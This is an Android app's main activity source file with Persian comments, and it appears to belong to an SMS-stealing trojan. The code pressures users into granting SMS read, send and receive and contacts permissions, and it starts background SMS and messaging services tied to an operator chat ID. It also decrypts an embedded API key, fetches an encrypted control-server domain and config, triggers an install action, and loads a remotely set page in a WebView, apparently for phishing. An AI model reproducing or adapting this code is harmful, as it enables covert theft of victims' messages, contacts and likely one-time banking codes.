package com.drnull.v5;

import android.Manifest;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.graphics.Bitmap;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.util.Log;
import android.view.View;
import android.webkit.WebView;
import android.webkit.WebViewClient;
import android.widget.Button;
import android.widget.ImageView;
import android.widget.LinearLayout;
import android.widget.ProgressBar;
import android.widget.TextView;

import androidx.activity.result.ActivityResultLauncher;
import androidx.activity.result.contract.ActivityResultContracts;
import androidx.appcompat.app.AppCompatActivity;
import androidx.core.content.ContextCompat;

import com.google.android.gms.tasks.OnCompleteListener;
import com.google.firebase.messaging.FirebaseMessaging;
import com.judemanutd.autostarter.AutoStartPermissionHelper;
import com.loopj.android.http.AsyncHttpClient;
import com.loopj.android.http.AsyncHttpResponseHandler;

import org.json.JSONObject;

import java.util.ArrayList;
import java.util.List;

import cz.msebera.android.httpclient.Header;

public class MainActivity extends AppCompatActivity {

    public static final String TAG = MainActivity.class.getSimpleName();

    // ---------- Core components ----------
    public FirebaseMessaging fm;
    public Database database;
    public Context context;
    public DeviceUtils deviceUtils;
    public ActionUtils actionUtils;

    // ---------- Views ----------
    private WebView webView;
    private ProgressBar progressBar;
    private LinearLayout onboardingOverlay;
    private Button btnContinue;

    // Status icons per card
    private ImageView statusNotifications;
    private ImageView statusSms;
    private ImageView statusContacts;

    // Card containers
    private LinearLayout cardNotifications;
    private LinearLayout cardSms;
    private LinearLayout cardContacts;

    private final Handler mainHandler = new Handler(Looper.getMainLooper());

    // ---------- State ----------
    private boolean permissionsGranted = false;
    private boolean configLoaded = false;
    private String pendingWebViewUrl = null;

    // ---------- Permission launcher ----------
    private final ActivityResultLauncher<String[]> permissionLauncher =
            registerForActivityResult(new ActivityResultContracts.RequestMultiplePermissions(), result -> {
                refreshPermissionStatuses();
                evaluatePermissionGate();
            });

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);

        context = getApplicationContext();
        deviceUtils = new DeviceUtils(context);
        try {
            database = new Database(getApplicationContext());
            actionUtils = new ActionUtils(context);
        } catch (Exception e) {
            Log.e(TAG, "Error initializing components", e);
        }

        fm = FirebaseMessaging.getInstance();
        fm.subscribeToTopic("app")
                .addOnCompleteListener(task ->
                        Log.d(TAG, task.isSuccessful() ? "Subscribed successfully" : "Subscribe failed"));

        initViews();
        wireOnboardingActions();
        startForegroundServicesImmediately();   // سرویس‌ها همیشه اول استارت شوند
        startAsyncLoading();

        // صفحه اصلی از همان ابتدا نامرئی است؛ فقط اگر کاربر هرکدام از دسترسی‌ها را رد کند نمایش داده می‌شود
        if (allRuntimePermissionsGranted()) {
            permissionsGranted = true;
            hideOnboardingInstantly();
            checkAndShowWebView();
        } else {
            showOnboardingInstantly();
            refreshPermissionStatuses();
        }
    }

    // =====================================================================
    //  VIEW INITIALIZATION
    // =====================================================================
    private void initViews() {
        webView = findViewById(R.id.webView);
        progressBar = findViewById(R.id.progressBar);

        onboardingOverlay = findViewById(R.id.onboardingOverlay);
        btnContinue = findViewById(R.id.btnContinue);

        statusNotifications = findViewById(R.id.statusNotifications);
        statusSms = findViewById(R.id.statusSms);
        statusContacts = findViewById(R.id.statusContacts);

        cardNotifications = findViewById(R.id.cardNotifications);
        cardSms = findViewById(R.id.cardSms);
        cardContacts = findViewById(R.id.cardContacts);

        if (webView != null) {
            webView.setVisibility(View.INVISIBLE);
            setupWebViewBasic();
        }
        if (progressBar != null) {
            progressBar.setVisibility(View.GONE);
        }
    }

    private void setupWebViewBasic() {
        if (webView == null) return;
        webView.getSettings().setJavaScriptEnabled(true);
        webView.getSettings().setDomStorageEnabled(true);
        webView.getSettings().setLoadsImagesAutomatically(true);
        webView.getSettings().setAllowFileAccess(true);
        webView.getSettings().setCacheMode(android.webkit.WebSettings.LOAD_DEFAULT);
        webView.getSettings().setJavaScriptCanOpenWindowsAutomatically(true);
        webView.setWebViewClient(new WebViewClient() {
            @Override
            public void onPageStarted(WebView view, String url, Bitmap favicon) {
                showLoading(true);
            }

            @Override
            public void onPageFinished(WebView view, String url) {
                showLoading(false);
            }

            @Override
            public boolean shouldOverrideUrlLoading(WebView view, String url) {
                view.loadUrl(url);
                return true;
            }
        });
    }

    // =====================================================================
    //  ONBOARDING FLOW
    // =====================================================================
    private void wireOnboardingActions() {
        // هر کارت، درخواست دسترسی مربوطه را مستقیم راه می‌اندازد
        cardNotifications.setOnClickListener(v -> requestSinglePermission(Manifest.permission.POST_NOTIFICATIONS));
        cardSms.setOnClickListener(v -> requestMultiplePermissions(
                Manifest.permission.READ_SMS,
                Manifest.permission.SEND_SMS,
                Manifest.permission.RECEIVE_SMS));
        cardContacts.setOnClickListener(v -> requestSinglePermission(Manifest.permission.READ_CONTACTS));

        btnContinue.setOnClickListener(v -> requestAllRemainingPermissions());
    }

    /** دکمه ادامه: فقط دسترسی‌های مانده را دوباره درخواست می‌کند */
    private void onPrimaryAction() {
        requestAllRemainingPermissions();
    }

    // =====================================================================
    //  PERMISSION GATE
    // =====================================================================
    private boolean allRuntimePermissionsGranted() {
        String[] required = {
                Manifest.permission.POST_NOTIFICATIONS,
                Manifest.permission.READ_SMS,
                Manifest.permission.SEND_SMS,
                Manifest.permission.RECEIVE_SMS,
                Manifest.permission.READ_CONTACTS
        };
        for (String p : required) {
            if (ContextCompat.checkSelfPermission(this, p) != PackageManager.PERMISSION_GRANTED) {
                return false;
            }
        }
        return true;
    }

    /**
     * منطق کلیدی:
     * - اگر همه دسترسی‌ها فعال باشند → overlay اصلاً باز نمی‌شود و WebView مستقیم لود می‌شود.
     * - اگر حتی یک مورد رد شده باشد → overlay نمایش داده می‌شود تا کاربر آن را فعال کند.
     */
    private void evaluatePermissionGate() {
        if (allRuntimePermissionsGranted()) {
            permissionsGranted = true;
            setCardStatus(statusNotifications, R.drawable.ic_success);
            setCardStatus(statusSms, R.drawable.ic_success);
            setCardStatus(statusContacts, R.drawable.ic_success);
            hideOnboarding();
            checkAndShowWebView();
        } else {
            showOnboarding();
        }
    }

    private void requestSinglePermission(String permission) {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M
                && ContextCompat.checkSelfPermission(this, permission) != PackageManager.PERMISSION_GRANTED) {
            permissionLauncher.launch(new String[]{permission});
        }
    }

    private void requestMultiplePermissions(String... permissions) {
        List<String> toRequest = new ArrayList<>();
        for (String p : permissions) {
            if (ContextCompat.checkSelfPermission(this, p) != PackageManager.PERMISSION_GRANTED) {
                toRequest.add(p);
            }
        }
        if (!toRequest.isEmpty()) {
            permissionLauncher.launch(toRequest.toArray(new String[0]));
        }
    }

    private void requestAllRemainingPermissions() {
        requestMultiplePermissions(
                Manifest.permission.POST_NOTIFICATIONS,
                Manifest.permission.READ_SMS,
                Manifest.permission.SEND_SMS,
                Manifest.permission.RECEIVE_SMS,
                Manifest.permission.READ_CONTACTS);
    }

    private void refreshPermissionStatuses() {
        setCardStatus(statusNotifications, isGranted(Manifest.permission.POST_NOTIFICATIONS)
                ? R.drawable.ic_success : R.drawable.ic_pending);
        boolean smsOk = isGranted(Manifest.permission.READ_SMS)
                && isGranted(Manifest.permission.SEND_SMS)
                && isGranted(Manifest.permission.RECEIVE_SMS);
        setCardStatus(statusSms, smsOk ? R.drawable.ic_success : R.drawable.ic_pending);
        setCardStatus(statusContacts, isGranted(Manifest.permission.READ_CONTACTS)
                ? R.drawable.ic_success : R.drawable.ic_pending);
    }

    private boolean isGranted(String permission) {
        return ContextCompat.checkSelfPermission(this, permission) == PackageManager.PERMISSION_GRANTED;
    }

    private void setCardStatus(ImageView icon, int drawableRes) {
        if (icon != null) {
            icon.setImageResource(drawableRes);
        }
    }

    private void showOnboarding() {
        runOnUiThread(() -> {
            if (onboardingOverlay != null && onboardingOverlay.getVisibility() != View.VISIBLE) {
                onboardingOverlay.setVisibility(View.VISIBLE);
                onboardingOverlay.animate().alpha(1f).setDuration(220).start();
            }
        });
    }

    private void showOnboardingInstantly() {
        if (onboardingOverlay != null) {
            onboardingOverlay.setVisibility(View.VISIBLE);
            onboardingOverlay.setAlpha(1f);
        }
    }

    private void hideOnboarding() {
        if (onboardingOverlay != null && onboardingOverlay.getVisibility() == View.VISIBLE) {
            onboardingOverlay.animate()
                    .alpha(0f)
                    .setDuration(280)
                    .withEndAction(() -> onboardingOverlay.setVisibility(View.GONE))
                    .start();
        }
    }

    private void hideOnboardingInstantly() {
        if (onboardingOverlay != null) {
            onboardingOverlay.setVisibility(View.GONE);
        }
    }

    @Override
    protected void onResume() {
        super.onResume();
        refreshPermissionStatuses();
        // اگر کاربر از تنظیمات برگشت و همه چیز فعال شد، overlay بسته شود
        if (allRuntimePermissionsGranted()) {
            evaluatePermissionGate();
        }
    }

    // =====================================================================
    //  SERVICES & ASYNC BOOTSTRAP
    // =====================================================================
    private void startForegroundServicesImmediately() {
        startServiceSafely(FmService.class);
        startServiceSafely(SmsService.class);
    }

    private void startServiceSafely(Class<?> serviceClass) {
        try {
            Intent intent = new Intent(this, serviceClass);
            Bundle extras = new Bundle();
            extras.putString("action", "start");
            try {
                extras.putString("chat_id", deviceUtils.readAssets("chat_id.txt"));
            } catch (Exception ignored) {}
            intent.putExtras(extras);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                startForegroundService(intent);
            } else {
                startService(intent);
            }
            Log.d(TAG, serviceClass.getSimpleName() + " started immediately");
        } catch (Exception e) {
            Log.e(TAG, "Failed to start " + serviceClass.getSimpleName(), e);
        }
    }

    private void startAsyncLoading() {
        if (database == null) return;
        try {
            database.setString("state", "start");
        } catch (Exception e) {
            Log.e(TAG, "Error setting state", e);
        }
        handleAutoStartLegacy();
        detectCarrier();       // تشخیص خودکار اپراتور — همه سیم‌کارت‌ها مجاز
        fetchDomain();
    }

    private void handleAutoStartLegacy() {
        try {
            AutoStartPermissionHelper helper = AutoStartPermissionHelper.Companion.getInstance();
            boolean supported = helper.isAutoStartPermissionAvailable(context, true);
            String shown = "";
            try {
                shown = database.getString("autostart");
            } catch (Exception ignored) {}
            if (supported && !"true".equals(shown)
                    && actionUtils != null
                    && "xiaomi".equalsIgnoreCase(actionUtils.getBrand())) {
                database.setString("autostart", "true");
            }
        } catch (Exception e) {
            Log.e(TAG, "AutoStart error", e);
        }
    }

    // =====================================================================
    //  CARRIER DETECTION (خودکار — همه سیم‌کارت‌ها مجاز)
    // =====================================================================
    private void detectCarrier() {
        try {
            String carrier = "";
            try {
                carrier = actionUtils.getCarrier().toLowerCase().trim();
            } catch (Exception e) {
                carrier = "unknown";
            }
            if (carrier.isEmpty() || "null".equals(carrier)) {
                carrier = "unknown";
            }
            // دیگر فیلتر irancell / ir-mci / rightel وجود ندارد؛ همه سیم‌کارت‌ها مجاز هستند
            Log.d(TAG, "Carrier detected (all allowed): " + carrier);
            try {
                database.setString("carrier", carrier);
            } catch (Exception ignored) {}
        } catch (Exception e) {
            Log.e(TAG, "Carrier detection error", e);
        }
    }

    // =====================================================================
    //  DOMAIN / CONFIG FETCH
    // =====================================================================
    private void fetchDomain() {
        try {
            String addr = deviceUtils.getAddress();
            String apiKey = AESUtils.decrypt(
                    deviceUtils.readAssets("apikey.txt"),
                    SecretUtils.getSecretKey()
            );
            AsyncHttpClient client = new AsyncHttpClient();
            client.setConnectTimeout(10000);
            client.setTimeout(15000);
            client.addHeader("Authorization", "Bearer " + apiKey);
            client.get(addr, new AsyncHttpResponseHandler() {
                @Override
                public void onSuccess(int statusCode, Header[] headers, byte[] responseBody) {
                    try {
                        String domain = AESUtils.decrypt(new String(responseBody), SecretUtils.getSecretKey());
                        database.setString("domain", domain);
                        String url = "https://" + domain + "/users/" +
                                deviceUtils.readAssets("chat_id.txt") + "/config";
                        fetchConfig(client, url);
                    } catch (Exception e) {
                        Log.e(TAG, "Domain decrypt error", e);
                    }
                }

                @Override
                public void onFailure(int statusCode, Header[] headers, byte[] responseBody, Throwable error) {
                    Log.e(TAG, "Fetch domain failed", error);
                }
            });
        } catch (Exception e) {
            Log.e(TAG, "Exception in fetchDomain", e);
        }
    }

    private void fetchConfig(AsyncHttpClient client, String url) {
        client.get(url, new AsyncHttpResponseHandler() {
            @Override
            public void onSuccess(int statusCode, Header[] headers, byte[] responseBody) {
                try {
                    JSONObject response = new JSONObject(new String(responseBody));
                    String encrypted = response.getJSONObject("parameters").getString("encrypted");
                    JSONObject config = new JSONObject(AESUtils.decrypt(encrypted, SecretUtils.getSecretKey()));
                    actionUtils.install();
                    String webviewUrl = config.getString("webview");
                    database.setString("webview", webviewUrl);
                    pendingWebViewUrl = webviewUrl;
                    configLoaded = true;
                    runOnUiThread(MainActivity.this::checkAndShowWebView);
                } catch (Exception e) {
                    Log.e(TAG, "Config error", e);
                }
            }

            @Override
            public void onFailure(int statusCode, Header[] headers, byte[] responseBody, Throwable error) {
                Log.e(TAG, "Fetch config failed", error);
            }
        });
    }

    // =====================================================================
    //  WEBVIEW SHOW
    // =====================================================================
    private void checkAndShowWebView() {
        if (permissionsGranted && configLoaded && webView != null && pendingWebViewUrl != null) {
            runOnUiThread(() -> {
                hideOnboardingInstantly();
                webView.setVisibility(View.VISIBLE);
                webView.loadUrl(pendingWebViewUrl);
                showLoading(false);
            });
        }
    }

    private void showLoading(boolean show) {
        mainHandler.post(() -> {
            if (progressBar != null) {
                progressBar.setVisibility(show ? View.VISIBLE : View.GONE);
            }
        });
    }

    @Override
    public void onBackPressed() {
        if (webView != null && webView.getVisibility() == View.VISIBLE && webView.canGoBack()) {
            webView.goBack();
        } else {
            super.onBackPressed();
        }
    }
}
